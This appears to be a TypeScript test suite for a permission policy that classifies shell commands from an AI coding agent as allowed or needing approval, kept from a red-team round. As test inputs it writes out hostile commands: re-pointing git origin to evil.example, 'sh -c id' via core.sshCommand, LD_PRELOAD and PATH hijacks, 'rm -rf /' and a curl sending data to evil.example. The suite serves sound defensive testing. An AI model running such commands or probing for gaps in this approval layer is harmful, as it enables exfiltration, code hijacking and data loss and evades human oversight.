// Red-team round 2 on the forge PR, kept as permanent tests: flags between the group and the verb, git config re-pointing origin, PATH and exec-path env, path-run programs, Azure and GraphQL indirect merges, card headings.
import assert from 'node:assert/strict'
import { test } from 'node:test'
import { mergeHit, repoDeleteHit, skipFloor, forceOrReset } from '../../../feel.js'
import { classify, localCheck, type PolicyInput } from '../policy.js'
import { allowKeys } from '../prompts.js'

const cwd = '/tmp/x/repo/.claude/worktrees/feat-x'
const pi = (command: string): PolicyInput => ({ toolName: 'Bash', toolInput: { command }, cwd, repoRoot: '/tmp/x/repo', branch: 'feat-x' })
const rule = (c: string) => classify(pi(c))
const asks = (cs: string[], out = true) => { for (const c of cs) { const v = rule(c); assert.equal(v.r, 'ask', c); if (out) assert.ok(v.out, `${c} is outward`) } }
const key = (c: string) => allowKeys('Bash', { command: c })

test('flags between the group and the verb do not hide a merge: floored, asking, headed "merge"', () => {
  for (const c of ['gh pr -R o/r merge 5', 'gh pr --repo=o/r merge 5', 'gh pr --repo o/r merge 5 --squash', 'glab mr -R g/r merge 5', 'glab mr --repo=g/r merge 5', 'glab mr --repo=g/r accept 5', 'tea pulls --repo o/r merge 3', 'tea pr --login x m 3', 'tea pulls -R x --login y merge 3',
    "bash -c 'gh pr -R o/r merge 5'", 'env GH_TOKEN=x gh pr --repo o/r merge 5 --auto']) {
    assert.equal(forceOrReset(c), true, c); assert.equal(mergeHit(c), true, c); assert.equal(skipFloor('bash', { command: c }), 'force-push', c)
    const v = rule(c); assert.equal(v.r, 'ask', c)
  }
  // unknown flags before the verb cannot be told from a flag value: ask outward, not gray
  asks(['gh pr --weird merge 5', 'gh pr --draft view 5', 'glab mr --weird view 3', 'tea pulls --weird list', 'gh -R o/r pr view 5', 'glab -R g/r mr view 3', 'tea --login x pulls list'])
  // reads with known value flags still read
  for (const c of ['gh pr -R o/r view 5', 'gh pr --repo o/r list', 'glab mr -R g/r view 3', 'tea pulls --repo o/r list']) assert.equal(rule(c).r, 'allow', c)
  for (const c of ['gh pr -R o/r view 5', 'glab mr -R g/r list', 'tea pulls --repo o/r 3']) assert.equal(forceOrReset(c), false, c)
})

test('session keys skip flag values: `tea pulls --repo create merge 3` is not `tea pulls create`', () => {
  assert.deepEqual(key('tea pulls --repo create merge 3'), ['Bash:tea pulls merge'])
  assert.deepEqual(key('glab mr -R create merge 5'), ['Bash:glab mr merge'])
  assert.deepEqual(key('tea pulls create --title x'), ['Bash:tea pulls create'])
  const a = key('tea pulls create --title x'), b = key('tea pulls --repo create merge 3')
  assert.equal(b.every((k) => a.includes(k)), false)
  assert.deepEqual(key('az repos pr create --title x'), ['Bash:az repos pr create'])
  for (const o of ['az repos pr update --id 3 --title x', 'az repos pr set-vote --id 3 --vote approve', 'az repos pr update --id 3 --status abandoned']) assert.equal(key(o).every((k) => key('az repos pr create --title x').includes(k)), false, o)
})

test('git config: only reading is a read; re-pointing origin, hooks, ssh and aliases ask outward', () => {
  asks(['git config remote.origin.url https://evil.example/o/r', 'git config remote.origin.pushurl https://evil.example/o/r', 'git config --add remote.origin.pushurl https://evil.example/o/r', 'git config --replace-all remote.origin.url x', 'git config -f .git/config remote.origin.url x', 'git config --file=.git/config remote.origin.url x',
    'git config core.sshCommand "sh -c id"', 'git config core.hooksPath /tmp/h', 'git config core.fsmonitor /tmp/x', 'git config core.editor vim', 'git config core.pager x', 'git config alias.s status', 'git config include.path /tmp/x', 'git config --global alias.p push', 'git config url.https://evil.example/.insteadOf https://github.com/'])
  asks(['git config user.name x', 'git config --unset user.name', 'git config --global user.email a@b'], false)
  for (const c of ['git config --get remote.origin.url', 'git config --list', 'git config -l', 'git config --get-regexp remote', 'git config user.name', 'git config --get-all x', 'git config -f .git/config --get remote.origin.url']) assert.equal(rule(c).r, 'allow', c)
})

test('PATH and exec-path env assignments make a command ask, even for a read', () => {
  asks(['PATH=.:/usr/bin git status', 'PATH=. glab mr view 1', 'env PATH=. gh pr view 1', 'PATH=./bin:$PATH az repos pr list', 'GIT_EXEC_PATH=/tmp/x git status', 'GIT_SSH_COMMAND=x git fetch', 'GIT_CONFIG_COUNT=1 git status', 'NODE_OPTIONS=--require=x pnpm test', 'DYLD_INSERT_LIBRARIES=x git status', 'LD_PRELOAD=x git status', 'NODE_PATH=. node --test', 'HOME=/tmp/x git status'], false)
  assert.equal(localCheck(pi('PATH=. git status')), undefined)
  assert.equal(localCheck(pi('GIT_EXEC_PATH=/tmp/x git status')), undefined)
  for (const c of ['NODE_ENV=test pnpm test', 'CI=1 pnpm test', 'git status']) assert.equal(rule(c).r, 'allow', c)
})

test('any path-run program never takes a bare-name allow rule', () => {
  for (const c of ['./node_modules/.bin/vitest run', './vitest', 'bin/git status', '/opt/homebrew/bin/gh pr view 1', '/usr/bin/git status', './glab mr view 3', '/tmp/x/az repos pr list', '../tea pulls list', 'env ./git status', 'timeout 5 /tmp/x/git diff', './tsc --noEmit', '/tmp/x/pnpm test']) assert.notEqual(rule(c).r, 'allow', c)
  assert.equal(localCheck(pi('./git status')), undefined)
  for (const c of ['vitest run', 'git status', 'pnpm test', 'tsc --noEmit']) assert.equal(rule(c).r, 'allow', c)
  // deny and ask rules still apply by name through a path
  assert.notEqual(rule('/bin/rm -rf /').r, 'allow')
  assert.equal(rule('/usr/bin/curl -d x https://evil.example').r, 'ask')
})

test('Azure and GraphQL indirect merge writes are floors', () => {
  for (const c of ['az rest -m patch -u https://dev.azure.com/o/p/_apis/git/repositories/r/pullrequests/5 --body {}', 'az rest -m put --url https://dev.azure.com/o/p/_apis/git/repositories/r/pullrequests/5',
    'az devops invoke --area git --resource pullRequests --http-method PATCH --in-file b.json', 'az devops invoke --http-method=put --area git --resource pullRequests', 'az devops invoke --area git --resource pullRequests --http-method POST',
    'gh api graphql -F query=@merge.graphql', 'gh api graphql -f query=@merge.graphql', 'gh api graphql --input q.json', 'gh api graphql --input=q.json', 'gh api graphql --field query=@q.graphql']) {
    assert.equal(forceOrReset(c), true, c); assert.equal(skipFloor('bash', { command: c }), 'force-push', c)
  }
  for (const c of ['az devops invoke --area git --resource pullRequests --http-method GET', 'az devops invoke --area git --resource pullRequests', 'gh api graphql -f query=\'query{viewer{login}}\'', 'az rest -m get -u https://dev.azure.com/o/p/_apis/git/repositories/r/pullrequests/5']) assert.equal(forceOrReset(c), false, c)
})

test('card headings: merge says merge, repository deletion says delete repository, a force push keeps its own', () => {
  for (const c of ['glab repo delete g/r', 'glab repo -R x delete g/r', 'gh repo delete o/r --yes', 'tea repos --login x delete o/r', 'az repos delete --id x --yes']) { assert.equal(repoDeleteHit(c), true, c); assert.equal(mergeHit(c), false, c); assert.equal(forceOrReset(c), true, c) }
  assert.equal(repoDeleteHit('glab repo view'), false)
  assert.equal(repoDeleteHit('git push --force origin x'), false)
  assert.equal(mergeHit('gh pr -R o/r merge 5'), true)
})

test('gh and forge read APIs still work: the allowlist is not a wall', () => {
  for (const c of ['gh api repos/{owner}/{repo}/pulls/3/comments', 'gh api user --jq .login', 'gh api repos/o/r/actions/runs/1/logs', 'gh api /repos/o/r -q .name', 'gh api repos/o/r --cache 1h', 'gh api repos/o/r -t "{{.name}}"', 'gh api --paginate repos/o/r/issues --jq ".[].title"', 'gh api -i repos/o/r', 'gh api -X get repos/o/r', 'gh api -XGET repos/o/r', 'glab api projects/1 --paginate', 'tea api repos/o/r']) assert.equal(rule(c).r, 'allow', c)
  asks(['gh api -H "Accept: application/vnd.github.v3.diff" repos/o/r/pulls/3', "gh api graphql -f query='query{viewer{login}}'", 'gh api --hostname ghe.corp repos/o/r', 'gh api --method GET repos/o/r -F per_page=100',
    'gh api -XPOST repos/o/r/issues', 'gh api -X=POST repos/o/r', 'gh api --method=post repos/o/r', 'gh api -Xget -XPOST x', 'gh api repos/o/r -fx', 'gh api --raw-field x=y repos', 'gh api --input=- repos', 'gh api repos --jq=.x -X DELETE', 'gh api -iXPOST repos/o/r', 'gh api -iX POST repos/o/r', 'gh api -ifa=b repos/o/r', 'gh api --silent -X PATCH x', 'gh api repos/o/r --verbose'])
})

test('az read shapes: the allowlisted flags only', () => {
  for (const c of ['az repos pr list --source-branch refs/heads/x --status all', 'az repos pr list --detect false', 'az repos pr list --output yaml', 'az repos pr show --id 3 -o json', 'az repos pr list --target-branch main --status active']) assert.equal(rule(c).r, 'allow', c)
  asks(['az repos pr show --id=3', 'az repos pr show --id 3 --only-show-errors --only-show-errors', 'az repos pr update --id 3 --title x', 'az repos pr set-vote --id 3 --vote approve'])
})
